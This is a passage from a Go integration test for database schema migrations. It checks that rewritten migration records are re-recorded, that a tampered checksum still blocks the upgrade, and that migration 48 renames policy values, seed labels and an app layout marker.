		t.Fatal("rewritten migrations must be listed")
	}
	for version, sums := range rewritten {
		if _, err := db.Exec(ctx, "UPDATE schema_migrations SET name=$1,checksum=$2,content_checksum=$3 WHERE version=$4",
			fmt.Sprintf("earlier-%d", version), sums[0], sums[1], version); err != nil {
			t.Fatal(err)
		}
	}
	if state, err := store.SchemaStatus(ctx, db.SQL); err != nil || len(state.Mismatched) != 0 {
		t.Fatal("records of the earlier text are not mismatches", state, err)
	}
	if err := db.Migrate(ctx); err != nil {
		t.Fatal("a database that ran the earlier text must upgrade", err)
	}
	migrations, err := store.Migrations()
	if err != nil {
		t.Fatal(err)
	}
	rows, err := db.Query(ctx, "SELECT version,name,content_checksum FROM schema_migrations ORDER BY version")
	if err != nil || len(rows) != len(migrations) {
		t.Fatal(rows, err)
	}
	for i, m := range migrations {
		if rows[i]["name"] != m.Name || rows[i]["content_checksum"] != store.ContentChecksum(m) {
			t.Fatal("rewritten records must be re-recorded as the current definition", m.Version, rows[i])
		}
	}
	// Any other checksum still stops the upgrade.
	if _, err = db.Exec(ctx, "UPDATE schema_migrations SET checksum='tampered' WHERE version=27"); err != nil {
		t.Fatal(err)
	}
	if err = db.Migrate(ctx); err == nil || !strings.Contains(err.Error(), "校验失败") {
		t.Fatal("an unknown record must still be rejected", err)
	}
	sum := sha256.Sum256([]byte(migrations[26].Name))
	if _, err = db.Exec(ctx, "UPDATE schema_migrations SET checksum=$1 WHERE version=27", hex.EncodeToString(sum[:])); err != nil {
		t.Fatal(err)
	}

	// Migration 48 converts the policy name, the layout marker and the seed labels that carried the retired name.
	c := loginTest(t, s)
	status, env, _ := call(t, s, "POST", "/api/environments", store.Row{"code": "names48", "name": "名称转换", "tier": "test"}, c, true)
	if status != 200 {
		t.Fatal(status, env)
	}
	_, review, _ := call(t, s, "POST", "/api/environments", store.Row{"code": "names48r", "name": "待核对", "tier": "test"}, c, true)
	if _, err = db.Exec(ctx, "UPDATE environments SET config_policy='policy-v0' WHERE id=$1", env["id"]); err != nil {
		t.Fatal(err)
	}
	if _, err = db.Exec(ctx, "UPDATE environments SET config_policy='review-required' WHERE id=$1", review["id"]); err != nil {
		t.Fatal(err)
	}
	if _, err = db.Exec(ctx, "INSERT INTO site_seed_receipts(bundle_name,environment_code,bundle_digest,result_json) VALUES('seed','names48','d',$1)",
		`{"groups":["CCE / ABC 铺底"],"description":"ABC log4j2.content。日志配置。","other":"CCE / 自定义 铺底"}`); err != nil {
		t.Fatal(err)
	}
	pid, _ := db.One(ctx, "SELECT MIN(id) AS id FROM projects WHERE deleted_at IS NULL")
	if _, err = db.Exec(ctx, "INSERT INTO apps(project_id,name,data,created_at,updated_at) VALUES($1,'names48-app',$2,CURRENT_TIMESTAMP,CURRENT_TIMESTAMP)", pid["id"], `{"spec":{"layout":"earlier","mode":"managed"}}`); err != nil {
		t.Fatal(err)
	}
	for _, statement := range migrations[47].SQL {
		if strings.HasPrefix(statement, "UPDATE ") {
			if _, err = db.Exec(ctx, statement); err != nil {
				t.Fatal(statement, err)
			}
		}
	}
	for id, want := range map[any]string{env["id"]: delivery.ConfigPolicy, review["id"]: "review-required"} {
		if row, err := db.One(ctx, "SELECT config_policy FROM environments WHERE id=$1", id); err != nil || row["config_policy"] != want {
			t.Fatal("config policy after migration 48", want, row, err)
		}
	}
	if row, err := db.One(ctx, "SELECT result_json FROM site_seed_receipts WHERE environment_code='names48'"); err != nil ||
		store.String(row["result_json"]) != `{"groups":["CCE 铺底"],"description":"log4j2.content。日志配置。","other":"CCE / 自定义 铺底"}` {
		t.Fatal("seed labels after migration 48", row, err)
	}
	if row, err := db.One(ctx, "SELECT data FROM apps WHERE name='names48-app'"); err != nil || store.String(row["data"]) != `{"spec":{"layout":"standard","mode":"managed"}}` {
		t.Fatal("layout marker after migration 48", row, err)
	}
}
